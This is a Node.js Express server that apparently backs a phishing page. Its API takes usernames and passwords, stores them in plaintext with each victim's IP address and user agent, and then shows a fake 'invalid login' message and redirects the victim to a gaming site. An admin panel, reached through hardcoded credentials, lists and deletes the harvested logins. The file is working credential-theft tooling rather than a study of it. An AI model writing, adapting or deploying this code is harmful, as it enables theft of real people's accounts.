const express = require("express");
const path = require("path");
const fs = require("fs");
const initSqlJs = require("sql.js");
const crypto = require("crypto");
const session = require("express-session");

const app = express();
let PORT = 3001;
const DB_FILE = "credentials.db";
const PORTS_TO_TRY = [3001, 3000, 3002, 3003, 8080, 8081, 5000];

// Session configuration
app.use(session({
  secret: 'playzone9-admin-secret-key-2026',
  resave: false,
  saveUninitialized: false,
  cookie: { 
    secure: false, // Set to true if using HTTPS
    maxAge: 24 * 60 * 60 * 1000 // 24 hours
  }
}));

let db = null;

// Initialize SQLite Database
async function initDatabase() {
  const SQL = await initSqlJs();
  
  if (fs.existsSync(DB_FILE)) {
    const buffer = fs.readFileSync(DB_FILE);
    db = new SQL.Database(buffer);
  } else {
    db = new SQL.Database();
  }

  // Create table if not exists
  db.run(`
    CREATE TABLE IF NOT EXISTS credentials (
      id INTEGER PRIMARY KEY AUTOINCREMENT,
      username TEXT NOT NULL,
      password TEXT NOT NULL,
      ip_address TEXT,
      user_agent TEXT,
      created_at TEXT DEFAULT CURRENT_TIMESTAMP
    )
  `);

  saveDatabase();
}

// Save database to file
function saveDatabase() {
  const data = db.export();
  const buffer = Buffer.from(data);
  fs.writeFileSync(DB_FILE, buffer);
}

// Hash password using crypto (built-in Node.js)
function hashPassword(password) {
  return crypto.createHash('sha256').update(password).digest('hex');
}

app.use(express.json());

// Serve static files but protect admin.html
app.use((req, res, next) => {
  if (req.path === '/admin.html' && !req.session.isAdmin) {
    return res.redirect('/');
  }
  next();
});

app.use(express.static(__dirname));

// Hardcoded admin credentials
const ADMIN_USERNAME = "ArpitY181104";
const ADMIN_PASSWORD = "ChalLawdeNikal@123443";

// Store credentials API
app.post("/api/store-credentials", (req, res) => {
  const { username, password } = req.body || {};

  if (!username || !password) {
    return res.status(400).json({
      ok: false,
      message: "Missing fields",
    });
  }

  try {
    // Check if admin credentials
    if (username === ADMIN_USERNAME && password === ADMIN_PASSWORD) {
      // Set admin session
      req.session.isAdmin = true;
      req.session.adminUsername = username;
      
      return res.json({
        ok: true,
        isAdmin: true,
        message: "Admin login successful",
        redirectUrl: "/admin.html"
      });
    }

    // Get client info
    const ipAddress = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';
    const userAgent = req.headers['user-agent'] || 'unknown';

    // Store plain password (for admin viewing)
    const now = new Date().toISOString();

    // Insert into database
    db.run(
      "INSERT INTO credentials (username, password, ip_address, user_agent, created_at) VALUES (?, ?, ?, ?, ?)",
      [username, password, ipAddress, userAgent, now]
    );

    saveDatabase();

    // Return invalid message and redirect URL for regular users
    return res.json({
      ok: false,
      message: "Username or password invalid",
      shouldRedirect: true,
      redirectUrl: "https://www.playzone9.games/" // Change this to your desired website
    });
  } catch (err) {
    console.error(err);
    return res.status(500).json({
      ok: false,
      message: "Server error",
    });
  }
});

// Middleware to check admin authentication
function requireAdmin(req, res, next) {
  if (!req.session.isAdmin) {
    return res.status(401).json({
      ok: false,
      message: "Unauthorized. Admin access required."
    });
  }
  next();
}

// Admin logout
app.post("/api/admin/logout", (req, res) => {
  req.session.destroy((err) => {
    if (err) {
      return res.status(500).json({ ok: false, message: "Logout failed" });
    }
    res.json({ ok: true, message: "Logged out successfully" });
  });
});

// Check admin session
app.get("/api/admin/check-session", (req, res) => {
  res.json({ 
    ok: true, 
    isAdmin: !!req.session.isAdmin,
    username: req.session.adminUsername || null
  });
});

// Admin API - Get all credentials
app.get("/api/admin/credentials", requireAdmin, (req, res) => {
  try {
    const result = db.exec(`
      SELECT 
        id,
        username,
        password,
        ip_address,
        user_agent,
        created_at
      FROM credentials
      ORDER BY id DESC
    `);

    const credentials = result.length > 0 ? result[0].values.map(row => ({
      id: row[0],
      username: row[1],
      password: row[2],
      ip_address: row[3],
      user_agent: row[4],
      created_at: row[5]
    })) : [];

    return res.json({
      ok: true,
      data: credentials,
      total: credentials.length
    });
  } catch (err) {
    console.error(err);
    return res.status(500).json({
      ok: false,
      message: "Server error"
    });
  }
});

// Admin API - Delete credential
app.delete("/api/admin/credentials/:id", requireAdmin, (req, res) => {
  try {
    const { id } = req.params;
    db.run("DELETE FROM credentials WHERE id = ?", [id]);
    saveDatabase();

    return res.json({
      ok: true,
      deleted: true
    });
  } catch (err) {
    console.error(err);
    return res.status(500).json({
      ok: false,
      message: "Server error"
    });
  }
});

// Admin API - Clear all credentials
app.delete("/api/admin/credentials", requireAdmin, (req, res) => {
  try {
    const result = db.exec("SELECT COUNT(*) as count FROM credentials");
    const count = result.length > 0 ? result[0].values[0][0] : 0;
    
    db.run("DELETE FROM credentials");
    saveDatabase();

    return res.json({
      ok: true,
      deleted: count
    });
  } catch (err) {
    console.error(err);
    return res.status(500).json({
      ok: false,
      message: "Server error"
    });
  }
});

// Function to try starting server on available port
function startServer(portIndex = 0) {
  // If PORT is provided by environment (Railway, Heroku, etc.), use it directly
  if (process.env.PORT) {
    app.listen(process.env.PORT, () => {
      console.log(`\n✅ Server started on production port: ${process.env.PORT}`);
    });
    return;
  }

  if (portIndex >= PORTS_TO_TRY.length) {
    console.error("❌ ERROR: All ports are busy. Please free up a port and try again.");
    console.error(`Tried ports: ${PORTS_TO_TRY.join(', ')}`);
    process.exit(1);
    return;
  }

  PORT = PORTS_TO_TRY[portIndex];
  
  const server = app.listen(PORT)
    .on('listening', () => {
      console.log(`\n✅ Server successfully started!`);
      console.log(`🌐 Server running at: http://localhost:${PORT}`);
      console.log(`🔐 Admin Dashboard: http://localhost:${PORT}/admin.html`);
      console.log(`⏰ Server started at: ${new Date().toLocaleString()}\n`);
    })
    .on('error', (err) => {
      if (err.code === 'EADDRINUSE') {
        console.log(`⚠️  Port ${PORT} is busy, trying next port...`);
        startServer(portIndex + 1);
      } else {
        console.error("❌ Server error:", err);
        process.exit(1);
      }
    });
}

// Initialize database and start server
initDatabase().then(() => {
  startServer();
}).catch(err => {
  console.error("Failed to initialize database:", err);
  process.exit(1);
});
